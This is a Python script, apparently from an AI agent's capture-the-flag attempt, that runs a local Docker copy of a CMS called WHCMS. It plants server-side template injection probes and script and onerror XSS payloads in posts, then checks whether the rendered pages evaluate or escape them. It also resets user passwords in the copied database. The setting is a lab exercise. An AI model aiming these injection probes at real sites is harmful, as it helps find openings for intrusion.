#!/usr/bin/env python3
from __future__ import annotations

import contextlib
import hashlib
import html
import http.cookiejar
import json
import os
import shutil
import signal
import socket
import sqlite3
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "docker_render_ssti_probe"
RUNTIME = OUT / "runtime"
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
DOCKER_HOST = os.environ.get("DOCKER_HOST") or f"unix://{Path.home()}/.colima/default/docker.sock"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):  # type: ignore[override]
        return None


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env["DOCKER_HOST"] = DOCKER_HOST
    return env


def sha256_hex(s: str) -> str:
    return hashlib.sha256(s.encode()).hexdigest()


def reset_runtime() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        dst = RUNTIME / rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(SRC_RUNTIME / rel, dst)
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    try:
        db.execute("update users set password_hash=? where username='reader'", (sha256_hex("readerpw"),))
        db.execute("update users set password_hash=? where username='whale'", (sha256_hex("whalepw"),))
        db.commit()
    finally:
        db.close()


def seed_direct_rows(nonce: str) -> list[dict]:
    ssti = f"SSTI_{nonce}_A{{{{7*7}}}}B<%= 7*7 %>C${{7*7}}D"
    raw = f"RAW_{nonce}_<script>window.R_{nonce}=1</script><img src=x onerror=window.I_{nonce}=1>"
    rows = [
        {
            "label": "title_all_markers",
            "title": f"T_{ssti}_{raw}",
            "body": f"body-control-{nonce}",
            "author": "whale",
            "created_at": "2099-01-01T00:00:00.000Z",
        },
        {
            "label": "body_all_markers",
            "title": f"body-field-{nonce}",
            "body": f"B_{ssti}_{raw}",
            "author": "whale",
            "created_at": "2099-01-02T00:00:00.000Z",
        },
        {
            "label": "author_all_markers",
            "title": f"author-field-{nonce}",
            "body": f"author-body-{nonce}",
            "author": f"A_{ssti}_{raw}",
            "created_at": "2099-01-03T00:00:00.000Z",
        },
        {
            "label": "created_at_all_markers",
            "title": f"date-field-{nonce}",
            "body": f"date-body-{nonce}",
            "author": "whale",
            "created_at": f"D_{ssti}_{raw}",
        },
    ]
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    try:
        cur = db.cursor()
        for row in rows:
            cur.execute(
                "insert into posts(title, body, public, author, created_at) values(?,?,?,?,?)",
                (row["title"], row["body"], 1, row["author"], row["created_at"]),
            )
            row["id"] = cur.lastrowid
        db.commit()
    finally:
        db.close()
    return rows


def start_web(port: int) -> tuple[str, subprocess.Popen[bytes]]:
    name = f"whcms-codex09-render-{os.getpid()}"
    cmd_script = """
set -euo pipefail
chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms
gosu whcms /app/bin/whcms-web
"""
    cmd = [
        "docker",
        "run",
        "--rm",
        "--name",
        name,
        "--platform",
        "linux/amd64",
        "-p",
        f"127.0.0.1:{port}:3000",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        cmd_script,
    ]
    proc = subprocess.Popen(
        cmd,
        stdout=(OUT / "docker.stdout").open("wb"),
        stderr=(OUT / "docker.stderr").open("wb"),
        env=docker_env(),
    )
    return name, proc


def fetch(opener: urllib.request.OpenerDirector, base: str, path: str, *, method: str = "GET", data: dict | None = None) -> dict:
    body = None
    headers = {}
    if data is not None:
        body = urllib.parse.urlencode(data, doseq=True).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(base + path, data=body, headers=headers, method=method)
    try:
        resp = opener.open(req, timeout=5)
    except urllib.error.HTTPError as err:
        resp = err
    raw = resp.read()
    text = raw.decode("utf-8", "replace")
    return {
        "path": path,
        "status": getattr(resp, "code", None),
        "location": resp.headers.get("Location"),
        "content_type": resp.headers.get("Content-Type"),
        "set_cookie": resp.headers.get("Set-Cookie"),
        "body": text,
    }


def wait_ready(proc: subprocess.Popen[bytes], port: int) -> None:
    base = f"http://127.0.0.1:{port}"
    opener = urllib.request.build_opener(NoRedirect)
    deadline = time.time() + 25
    last = None
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"web exited early rc={proc.returncode}")
        try:
            if fetch(opener, base, "/")["status"] == 200:
                return
        except Exception as exc:
            last = repr(exc)
        time.sleep(0.25)
    raise RuntimeError(f"web not ready: {last}")


def classify_text(text: str, nonce: str) -> dict:
    raw_script = f"<script>window.R_{nonce}=1</script>" in text or f"<script>window.ROUTE_{nonce}=1</script>" in text
    raw_img = f"<img src=x onerror=window.I_{nonce}=1>" in text or f"<img src=x onerror=window.RT_{nonce}=1>" in text
    escaped_script = html.escape(f"<script>window.R_{nonce}=1</script>") in text or html.escape(f"<script>window.ROUTE_{nonce}=1</script>") in text
    escaped_img = html.escape(f"<img src=x onerror=window.I_{nonce}=1>") in text or html.escape(f"<img src=x onerror=window.RT_{nonce}=1>") in text
    raw_ejs = "<%= 7*7 %>" in text or "<%= 7*7 %>".replace("*", " * ") in text
    escaped_ejs = "&lt;%= 7*7 %&gt;" in text
    raw_hbs = "{{7*7}}" in text
    raw_tpl = "${7*7}" in text
    evaluated_bundle = f"SSTI_{nonce}_A49B49C49D" in text or f"ROUTE_{nonce}_49_49_49" in text
    commandish = any(x in text for x in ["uid=", "gid=", "groups=", "NHNC{"])
    marker_pos = min([p for p in [text.find(nonce), text.find("SSTI_"), text.find("RAW_"), text.find("ROUTE_")] if p >= 0] or [-1])
    snippet = ""
    if marker_pos >= 0:
        snippet = text[max(0, marker_pos - 180) : marker_pos + 420]
    return {
        "has_nonce": nonce in text,
        "raw_script": raw_script,
        "raw_img": raw_img,
        "escaped_script": escaped_script,
        "escaped_img": escaped_img,
        "raw_ejs": raw_ejs,
        "escaped_ejs": escaped_ejs,
        "raw_hbs": raw_hbs,
        "raw_template_literal": raw_tpl,
        "evaluated_bundle": evaluated_bundle,
        "commandish_output": commandish,
        "snippet": snippet,
    }


def route_create_posts(opener: urllib.request.OpenerDirector, base: str, nonce: str) -> dict:
    login = fetch(opener, base, f"/login?{urllib.parse.urlencode({'username': 'reader', 'password': 'readerpw'})}")
    payloads = [
        {
            "label": "route_plain_ssti_body",
            "data": {
                "title": f"route-title-{nonce}",
                "body": f"ROUTE_{nonce}_{{{{7*7}}}}_<%= 7*7 %>_${{7*7}}_<script>window.ROUTE_{nonce}=1</script>",
                "public": "1",
            },
        },
        {
            "label": "route_plain_ssti_title",
            "data": {
                "title": f"ROUTE_TITLE_{nonce}_{{{{7*7}}}}_<%= 7*7 %>_${{7*7}}_<img src=x onerror=window.RT_{nonce}=1>",
                "body": f"route-body-{nonce}",
                "public": "1",
            },
        },
    ]
    attempts = []
    for payload in payloads:
        resp = fetch(opener, base, "/dashboard/posts", method="POST", data=payload["data"])
        attempts.append({"label": payload["label"], "request": payload["data"], "response": {k: resp[k] for k in resp if k != "body"}, "body_head": resp["body"][:500]})
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    try:
        route_rows = [
            dict(zip(["id", "title", "body", "public", "author", "created_at"], row))
            for row in db.execute(
                "select id,title,body,public,author,created_at from posts where title like ? or body like ? order by id",
                (f"%{nonce}%", f"%{nonce}%"),
            ).fetchall()
        ]
    finally:
        db.close()
    return {"login": {k: login[k] for k in login if k != "body"}, "attempts": attempts, "route_rows": route_rows}


def main() -> int:
    nonce = os.environ.get("WHCMS_RENDER_NONCE") or f"codex09{int(time.time())}"
    reset_runtime()
    direct_rows = seed_direct_rows(nonce)
    port = free_port()
    name, proc = start_web(port)
    base = f"http://127.0.0.1:{port}"
    pages: dict[str, dict] = {}
    route_info: dict = {}
    try:
        wait_ready(proc, port)
        anon = urllib.request.build_opener(NoRedirect)
        pages["/"] = fetch(anon, base, "/")
        for row in direct_rows:
            pages[f"/post/{row['id']}"] = fetch(anon, base, f"/post/{row['id']}")
        jar = http.cookiejar.CookieJar()
        authed = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar), NoRedirect)
        route_info = route_create_posts(authed, base, nonce)
        pages["/dashboard"] = fetch(authed, base, "/dashboard")
        pages["/after-route-index"] = fetch(anon, base, "/")
        for row in route_info["route_rows"]:
            pages[f"/post/{row['id']}-route"] = fetch(anon, base, f"/post/{row['id']}")
    finally:
        subprocess.run(["docker", "rm", "-f", name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, env=docker_env())
        if proc.poll() is None:
            proc.send_signal(signal.SIGTERM)
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.send_signal(signal.SIGKILL)
                proc.wait(timeout=3)

    checks = {
        path: {
            "status": page["status"],
            "location": page["location"],
            "content_type": page["content_type"],
            **classify_text(page["body"], nonce),
        }
        for path, page in pages.items()
    }
    report = {
        "image": IMAGE,
        "nonce": nonce,
        "port": port,
        "direct_rows": direct_rows,
        "route_info": route_info,
        "checks": checks,
        "pages": pages,
    }
    summary = {
        "image": IMAGE,
        "nonce": nonce,
        "direct_ids": [r["id"] for r in direct_rows],
        "route_ids": [r["id"] for r in route_info.get("route_rows", [])],
        "raw_pages": [p for p, c in checks.items() if c["raw_script"] or c["raw_img"]],
        "evaluated_pages": [p for p, c in checks.items() if c["evaluated_bundle"]],
        "escaped_pages": [p for p, c in checks.items() if c["escaped_script"] or c["escaped_img"] or c["escaped_ejs"]],
        "statuses": {p: c["status"] for p, c in checks.items()},
    }
    OUT.mkdir(parents=True, exist_ok=True)
    (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
